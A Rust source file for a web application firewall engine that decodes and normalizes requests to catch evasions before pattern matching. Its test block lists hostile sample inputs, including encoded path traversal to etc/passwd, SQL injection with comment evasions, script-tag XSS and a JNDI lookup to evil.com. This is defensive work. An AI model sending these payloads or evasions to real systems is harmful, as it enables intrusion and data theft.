use std::cell::RefCell;

use aho_corasick::{AhoCorasick, AhoCorasickKind, MatchKind};

use crate::error::PluginError;

pub const MAX_BODY_SCAN_BYTES: usize = 32 * 1024;
const STACK_BUF_BYTES: usize = 1024;

const FLAG_DECODE: u8 = 1 << 0;
const FLAG_COMPACT: u8 = 1 << 1;

#[derive(Clone, Copy, PartialEq, Eq)]
pub(crate) enum ScanContext {
    Path,
    Query,
    Header,
    RawBody,
    FormBody,
}

impl ScanContext {
    #[inline(always)]
    const fn convert_plus(self) -> bool {
        matches!(self, Self::Query | Self::FormBody)
    }

    #[inline(always)]
    const fn is_query_like(self) -> bool {
        matches!(self, Self::Query | Self::FormBody)
    }

    #[inline(always)]
    const fn normalize_backslash(self) -> bool {
        matches!(self, Self::Path)
    }
}

thread_local! {
    static TLS_SCRATCH: RefCell<Vec<u8>> = const { RefCell::new(Vec::new()) };
}

#[derive(Clone, Debug)]
pub struct WafEngine {
    ac: Option<AhoCorasick>,
}

impl WafEngine {
    pub fn compile(patterns: &[String]) -> Result<Self, PluginError> {
        if patterns.is_empty() {
            return Ok(Self { ac: None });
        }

        let ac = AhoCorasick::builder()
            .ascii_case_insensitive(true)
            .kind(Some(AhoCorasickKind::DFA))
            .match_kind(MatchKind::Standard)
            .build(patterns)
            .map_err(|e| PluginError::Config(format!("Failed to compile WAF automaton: {e}")))?;

        Ok(Self { ac: Some(ac) })
    }

    #[inline(always)]
    pub fn is_empty(&self) -> bool {
        self.ac.is_none()
    }

    #[inline]
    pub(crate) fn matches(&self, input: &[u8], ctx: ScanContext) -> bool {
        let Some(ac) = &self.ac else {
            return false;
        };
        if input.is_empty() {
            return false;
        }

        let flags = classify_bytes(input, ctx);
        if flags == 0 {
            return ac.find(input).is_some();
        }

        if (flags & FLAG_DECODE) == 0 {
            if ac.find(input).is_some() {
                return true;
            }
            return scan_compact_only(ac, input, ctx);
        }

        with_scratch(input.len(), |buf| scan_decoded(ac, input, ctx, buf))
    }
}

#[inline]
fn with_scratch<R>(len: usize, f: impl FnOnce(&mut [u8]) -> R) -> R {
    if len <= STACK_BUF_BYTES {
        let mut buf = [0u8; STACK_BUF_BYTES];
        return f(&mut buf[..len]);
    }
    if len <= MAX_BODY_SCAN_BYTES {
        return TLS_SCRATCH.with(|cell| {
            let mut scratch = cell.borrow_mut();
            if scratch.len() < len {
                scratch.resize(len, 0);
            }
            f(&mut scratch[..len])
        });
    }
    let mut heap_buf = vec![0u8; len];
    f(&mut heap_buf)
}

#[inline]
fn scan_decoded(ac: &AhoCorasick, input: &[u8], ctx: ScanContext, buf: &mut [u8]) -> bool {
    let (decoded_len, has_compaction) = decode_percent_passes(input, ctx, buf);
    if ac.find(&buf[..decoded_len]).is_some() {
        return true;
    }
    if has_compaction
        && let Some(first_mut) = find_first_compaction_offset(&buf[..decoded_len], ctx)
    {
        let compact_len = compact_evasions_at(buf, decoded_len, first_mut, ctx);
        return ac.find(&buf[..compact_len]).is_some();
    }
    false
}

#[inline]
fn scan_compact_only(ac: &AhoCorasick, input: &[u8], ctx: ScanContext) -> bool {
    let Some(first_mut) = find_first_compaction_offset(input, ctx) else {
        return false;
    };
    with_scratch(input.len(), |buf| {
        buf.copy_from_slice(input);
        let compact_len = compact_evasions_at(buf, input.len(), first_mut, ctx);
        ac.find(&buf[..compact_len]).is_some()
    })
}

#[inline]
fn classify_bytes(bytes: &[u8], ctx: ScanContext) -> u8 {
    let convert_plus = ctx.convert_plus();
    let norm_backslash = ctx.normalize_backslash();
    let mut flags = 0u8;
    let mut i = 0usize;

    #[cfg(target_arch = "x86_64")]
    let (mut prev_space, mut prev_dash, mut prev_slash) = {
        use core::arch::x86_64::*;

        // SAFETY: SSE2 is baseline on x86_64 (and AVX2 is compile-time gated below);
        // each loop iteration checks remaining slice bounds before unaligned SIMD loads.
        unsafe {
            let mut p_sp = 0u32;
            let mut p_da = 0u32;
            let mut p_sl = 0u32;

            #[cfg(target_feature = "avx2")]
            if bytes.len() >= 32 {
                let v_pct = _mm256_set1_epi8(b'%' as i8);
                let v_zero = _mm256_set1_epi8(0);
                let v_plus = _mm256_set1_epi8(b'+' as i8);
                let v_hash = _mm256_set1_epi8(b'#' as i8);
                let v_bslash = _mm256_set1_epi8(b'\\' as i8);
                let v_space = _mm256_set1_epi8(b' ' as i8);
                let v_dash = _mm256_set1_epi8(b'-' as i8);
                let v_slash = _mm256_set1_epi8(b'/' as i8);
                let v_star = _mm256_set1_epi8(b'*' as i8);
                let v_8 = _mm256_set1_epi8(8);
                let v_14 = _mm256_set1_epi8(14);

                while i + 32 <= bytes.len() {
                    let v = _mm256_loadu_si256(bytes.as_ptr().add(i).cast::<__m256i>());
                    let mut dec = _mm256_or_si256(
                        _mm256_cmpeq_epi8(v, v_pct),
                        _mm256_cmpeq_epi8(v, v_zero),
                    );
                    if convert_plus {
                        dec = _mm256_or_si256(dec, _mm256_cmpeq_epi8(v, v_plus));
                    }
                    if _mm256_movemask_epi8(dec) != 0 {
                        return FLAG_DECODE;
                    }

                    if flags == 0 {
                        let ctrl_ws = _mm256_and_si256(
                            _mm256_cmpgt_epi8(v, v_8),
                            _mm256_cmpgt_epi8(v_14, v),
                        );
                        let mut cmp = _mm256_or_si256(ctrl_ws, _mm256_cmpeq_epi8(v, v_hash));
                        if norm_backslash {
                            cmp = _mm256_or_si256(cmp, _mm256_cmpeq_epi8(v, v_bslash));
                        }
                        if _mm256_movemask_epi8(cmp) != 0 {
                            flags = FLAG_COMPACT;
                        } else {
                            let sp = _mm256_movemask_epi8(_mm256_cmpeq_epi8(v, v_space)) as u32;
                            let da = _mm256_movemask_epi8(_mm256_cmpeq_epi8(v, v_dash)) as u32;
                            let sl = _mm256_movemask_epi8(_mm256_cmpeq_epi8(v, v_slash)) as u32;
                            let st = _mm256_movemask_epi8(_mm256_cmpeq_epi8(v, v_star)) as u32;
                            if (sp & ((sp << 1) | p_sp)) != 0
                                || (da & ((da << 1) | p_da)) != 0
                                || (st & ((sl << 1) | p_sl)) != 0
                            {
                                flags = FLAG_COMPACT;
                            }
                            p_sp = sp >> 31;
                            p_da = da >> 31;
                            p_sl = sl >> 31;
                        }
                    }
                    i += 32;
                }
            }

            if i + 16 <= bytes.len() {
                let v_pct = _mm_set1_epi8(b'%' as i8);
                let v_zero = _mm_set1_epi8(0);
                let v_plus = _mm_set1_epi8(b'+' as i8);
                let v_hash = _mm_set1_epi8(b'#' as i8);
                let v_bslash = _mm_set1_epi8(b'\\' as i8);
                let v_space = _mm_set1_epi8(b' ' as i8);
                let v_dash = _mm_set1_epi8(b'-' as i8);
                let v_slash = _mm_set1_epi8(b'/' as i8);
                let v_star = _mm_set1_epi8(b'*' as i8);
                let v_8 = _mm_set1_epi8(8);
                let v_14 = _mm_set1_epi8(14);

                while i + 16 <= bytes.len() {
                    let v = _mm_loadu_si128(bytes.as_ptr().add(i).cast::<__m128i>());
                    let mut dec = _mm_or_si128(_mm_cmpeq_epi8(v, v_pct), _mm_cmpeq_epi8(v, v_zero));
                    if convert_plus {
                        dec = _mm_or_si128(dec, _mm_cmpeq_epi8(v, v_plus));
                    }
                    if _mm_movemask_epi8(dec) != 0 {
                        return FLAG_DECODE;
                    }

                    if flags == 0 {
                        let ctrl_ws =
                            _mm_and_si128(_mm_cmpgt_epi8(v, v_8), _mm_cmpgt_epi8(v_14, v));
                        let mut cmp = _mm_or_si128(ctrl_ws, _mm_cmpeq_epi8(v, v_hash));
                        if norm_backslash {
                            cmp = _mm_or_si128(cmp, _mm_cmpeq_epi8(v, v_bslash));
                        }
                        if _mm_movemask_epi8(cmp) != 0 {
                            flags = FLAG_COMPACT;
                        } else {
                            let sp = _mm_movemask_epi8(_mm_cmpeq_epi8(v, v_space)) as u32;
                            let da = _mm_movemask_epi8(_mm_cmpeq_epi8(v, v_dash)) as u32;
                            let sl = _mm_movemask_epi8(_mm_cmpeq_epi8(v, v_slash)) as u32;
                            let st = _mm_movemask_epi8(_mm_cmpeq_epi8(v, v_star)) as u32;
                            if (sp & ((sp << 1) | p_sp)) != 0
                                || (da & ((da << 1) | p_da)) != 0
                                || (st & ((sl << 1) | p_sl)) != 0
                            {
                                flags = FLAG_COMPACT;
                            }
                            p_sp = (sp >> 15) & 1;
                            p_da = (da >> 15) & 1;
                            p_sl = (sl >> 15) & 1;
                        }
                    }
                    i += 16;
                }
            }
            (p_sp != 0, p_da != 0, p_sl != 0)
        }
    };

    #[cfg(not(target_arch = "x86_64"))]
    let (mut prev_space, mut prev_dash, mut prev_slash) = (false, false, false);

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'%' || b == 0 || (convert_plus && b == b'+') {
            return FLAG_DECODE;
        }
        if flags == 0 {
            if matches!(b, b'\t' | b'\r' | b'\n' | 0x0b | 0x0c | b'#')
                || (norm_backslash && b == b'\\')
                || (b == b' ' && prev_space)
                || (b == b'-' && prev_dash)
                || (b == b'*' && prev_slash)
            {
                flags = FLAG_COMPACT;
            }
            prev_space = b == b' ';
            prev_dash = b == b'-';
            prev_slash = b == b'/';
        }
        i += 1;
    }

    flags
}

#[inline(always)]
const fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

#[inline(always)]
const fn is_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\r' | b'\n' | 0x0b | 0x0c)
}

fn decode_pass(src: &[u8], dst: &mut [u8], ctx: ScanContext) -> (usize, bool, bool, bool) {
    let convert_plus = ctx.convert_plus();
    let norm_backslash = ctx.normalize_backslash();
    let mut r = 0;
    let mut w = 0;
    let mut changed = false;
    let mut has_percent = false;
    let mut has_compaction = false;
    let mut prev_space = false;

    while r < src.len() {
        let mut b = src[r];
        if b == b'%' && r + 2 < src.len() {
            if let (Some(h), Some(l)) = (hex_val(src[r + 1]), hex_val(src[r + 2])) {
                b = (h << 4) | l;
                changed = true;
                r += 3;
            } else {
                r += 1;
            }
        } else {
            r += 1;
        }

        if b == 0 {
            changed = true;
            continue;
        }
        if convert_plus && b == b'+' {
            b = b' ';
        }
        if b == b'%' {
            has_percent = true;
        }
        if matches!(b, b'\t' | b'\r' | b'\n' | 0x0b | 0x0c | b'#')
            || (norm_backslash && b == b'\\')
            || (b == b' ' && prev_space)
            || (w > 0 && ((dst[w - 1] == b'/' && b == b'*') || (dst[w - 1] == b'-' && b == b'-')))
        {
            has_compaction = true;
        }
        prev_space = b == b' ';
        dst[w] = b;
        w += 1;
    }

    (w, changed, has_percent, has_compaction)
}

fn decode_percent_passes(input: &[u8], ctx: ScanContext, buf: &mut [u8]) -> (usize, bool) {
    let (mut len, mut changed, mut has_percent, mut has_compaction) = decode_pass(input, buf, ctx);

    for _ in 1..3 {
        if !changed || !has_percent {
            break;
        }
        let convert_plus = ctx.convert_plus();
        let norm_backslash = ctx.normalize_backslash();
        let mut r = 0;
        let mut w = 0;
        changed = false;
        has_percent = false;
        let mut prev_space = false;

        while r < len {
            let mut b = buf[r];
            if b == b'%' && r + 2 < len {
                if let (Some(h), Some(l)) = (hex_val(buf[r + 1]), hex_val(buf[r + 2])) {
                    b = (h << 4) | l;
                    changed = true;
                    r += 3;
                } else {
                    r += 1;
                }
            } else {
                r += 1;
            }

            if b == 0 {
                changed = true;
                continue;
            }
            if convert_plus && b == b'+' {
                b = b' ';
            }
            if b == b'%' {
                has_percent = true;
            }
            if matches!(b, b'\t' | b'\r' | b'\n' | 0x0b | 0x0c | b'#')
                || (norm_backslash && b == b'\\')
                || (b == b' ' && prev_space)
                || (w > 0
                    && ((buf[w - 1] == b'/' && b == b'*') || (buf[w - 1] == b'-' && b == b'-')))
            {
                has_compaction = true;
            }
            prev_space = b == b' ';
            buf[w] = b;
            w += 1;
        }
        len = w;
    }

    (len, has_compaction)
}

#[inline]
fn find_block_comment_end(
    buf: &[u8],
    start: usize,
    len: usize,
    stop_at_amp: bool,
) -> Result<usize, usize> {
    let mut end = start;
    while end + 1 < len {
        if stop_at_amp && buf[end] == b'&' {
            return Err(end);
        }
        if buf[end] == b'*' && buf[end + 1] == b'/' {
            return Ok(end + 2);
        }
        end += 1;
    }
    Err(len)
}

#[inline]
fn find_line_comment_end(
    buf: &[u8],
    start: usize,
    len: usize,
    stop_at_amp: bool,
) -> Result<usize, usize> {
    let mut end = start;
    while end < len {
        let b = buf[end];
        if stop_at_amp && b == b'&' {
            return Err(end);
        }
        if b == b'\n' || b == b'\r' {
            let mut next = end + 1;
            while next < len && (buf[next] == b'\n' || buf[next] == b'\r') {
                next += 1;
            }
            return Ok(next);
        }
        end += 1;
    }
    Err(len)
}

fn find_first_compaction_offset(src: &[u8], ctx: ScanContext) -> Option<usize> {
    let len = src.len();
    let stop_at_amp = ctx.is_query_like();
    let norm_backslash = ctx.normalize_backslash();
    let mut r = 0usize;
    let mut last_was_space = false;
    let mut no_close_comment_until = 0usize;
    let mut no_newline_until = 0usize;

    while r < len {
        let b = src[r];
        if b == b'/' && r + 1 < len && src[r + 1] == b'*' {
            if r + 2 < len && src[r + 2] == b'!' {
                return Some(r);
            }
            if r >= no_close_comment_until {
                match find_block_comment_end(src, r + 2, len, stop_at_amp) {
                    Ok(_) => return Some(r),
                    Err(limit) => no_close_comment_until = limit,
                }
            }
        } else if b == b'-' && r + 1 < len && src[r + 1] == b'-' && r >= no_newline_until {
            match find_line_comment_end(src, r + 2, len, stop_at_amp) {
                Ok(_) => return Some(r),
                Err(limit) => no_newline_until = limit,
            }
        } else if b == b'#' && r >= no_newline_until {
            match find_line_comment_end(src, r + 1, len, stop_at_amp) {
                Ok(_) => return Some(r),
                Err(limit) => no_newline_until = limit,
            }
        } else if (norm_backslash && b == b'\\')
            || matches!(b, b'\t' | b'\r' | b'\n' | 0x0b | 0x0c)
            || (b == b' ' && last_was_space)
        {
            return Some(r);
        }

        last_was_space = b == b' ';
        r += 1;
    }

    None
}

fn compact_evasions_at(buf: &mut [u8], len: usize, start: usize, ctx: ScanContext) -> usize {
    let stop_at_amp = ctx.is_query_like();
    let norm_backslash = ctx.normalize_backslash();
    let mut r = start;
    let mut w = start;
    let mut last_was_space = start > 0 && buf[start - 1] == b' ';
    let mut in_mysql_versioned = false;
    let mut no_close_comment_until = 0usize;
    let mut no_newline_until = 0usize;

    while r < len {
        if in_mysql_versioned && buf[r] == b'*' && r + 1 < len && buf[r + 1] == b'/' {
            in_mysql_versioned = false;
            r += 2;
            if !last_was_space {
                buf[w] = b' ';
                w += 1;
                last_was_space = true;
            }
            continue;
        }

        if buf[r] == b'/' && r + 1 < len && buf[r + 1] == b'*' {
            if r + 2 < len && buf[r + 2] == b'!' {
                r += 3;
                while r < len && buf[r].is_ascii_digit() {
                    r += 1;
                }
                in_mysql_versioned = true;
                if !last_was_space {
                    buf[w] = b' ';
                    w += 1;
                    last_was_space = true;
                }
                continue;
            }

            if r >= no_close_comment_until {
                match find_block_comment_end(buf, r + 2, len, stop_at_amp) {
                    Ok(next) => {
                        r = next;
                        if !last_was_space {
                            buf[w] = b' ';
                            w += 1;
                            last_was_space = true;
                        }
                        continue;
                    }
                    Err(limit) => no_close_comment_until = limit,
                }
            }
        }

        if buf[r] == b'-' && r + 1 < len && buf[r + 1] == b'-' && r >= no_newline_until {
            match find_line_comment_end(buf, r + 2, len, stop_at_amp) {
                Ok(next) => {
                    r = next;
                    if !last_was_space {
                        buf[w] = b' ';
                        w += 1;
                        last_was_space = true;
                    }
                    continue;
                }
                Err(limit) => no_newline_until = limit,
            }
        }

        if buf[r] == b'#' && r >= no_newline_until {
            match find_line_comment_end(buf, r + 1, len, stop_at_amp) {
                Ok(next) => {
                    r = next;
                    if !last_was_space {
                        buf[w] = b' ';
                        w += 1;
                        last_was_space = true;
                    }
                    continue;
                }
                Err(limit) => no_newline_until = limit,
            }
        }

        let mut b = buf[r];
        if stop_at_amp && b == b'&' {
            in_mysql_versioned = false;
        }
        if norm_backslash && b == b'\\' {
            b = b'/';
        }
        if is_ws(b) {
            if !last_was_space {
                buf[w] = b' ';
                w += 1;
                last_was_space = true;
            }
        } else {
            buf[w] = b;
            w += 1;
            last_was_space = false;
        }
        r += 1;
    }

    w
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn anti_evasion_scan() {
        let engine = WafEngine::compile(&[
            "../".into(),
            "union select".into(),
            "<script".into(),
            "${jndi:".into(),
        ])
        .unwrap();

        assert!(engine.matches(b"/static/%252e%252e%252fetc/passwd", ScanContext::Path));
        assert!(engine.matches(b"/static/%%32%65%%32%65%%32%66etc/passwd", ScanContext::Path));
        assert!(engine.matches(b"/static/..%5cetc%5cpasswd", ScanContext::Path));
        assert!(engine.matches(b"/static/%2e%00%2e/etc/passwd", ScanContext::Path));

        assert!(engine.matches(b"id=1+UNION%2F*evasion*%2FSELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION/*$*/SELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION/*<*/SELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+/*!50000UNION*/+/*!50000SELECT*/+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION--comment%0ASELECT+1", ScanContext::Query));
        assert!(engine.matches(b"id=1+UNION%0bSELECT+1", ScanContext::Query));

        assert!(engine.matches(b"q=/*<script>alert(1)</script>*/", ScanContext::Query));
        assert!(engine.matches(b"q=<scr%00ipt>alert(1)</script>", ScanContext::Query));
        assert!(engine.matches(b"/*${jndi:ldap://evil.com}*/", ScanContext::Header));

        assert!(!engine.matches(b"a=/*&id=union+hello&b=*/", ScanContext::Query));
        assert!(engine.matches(b"a=/*&id=union+select&b=*/", ScanContext::Query));
        assert!(!engine.matches(b"q=hello--world&next=test", ScanContext::Query));

        assert!(engine.matches(b"user=1+UNION+SELECT+1", ScanContext::FormBody));
        assert!(!engine.matches(b"{\"userId\":\"Alice\",\"ok\":true}", ScanContext::RawBody));
        assert!(!engine.matches(b"a=/*!50000&b=union*/+select", ScanContext::Query));
    }
}
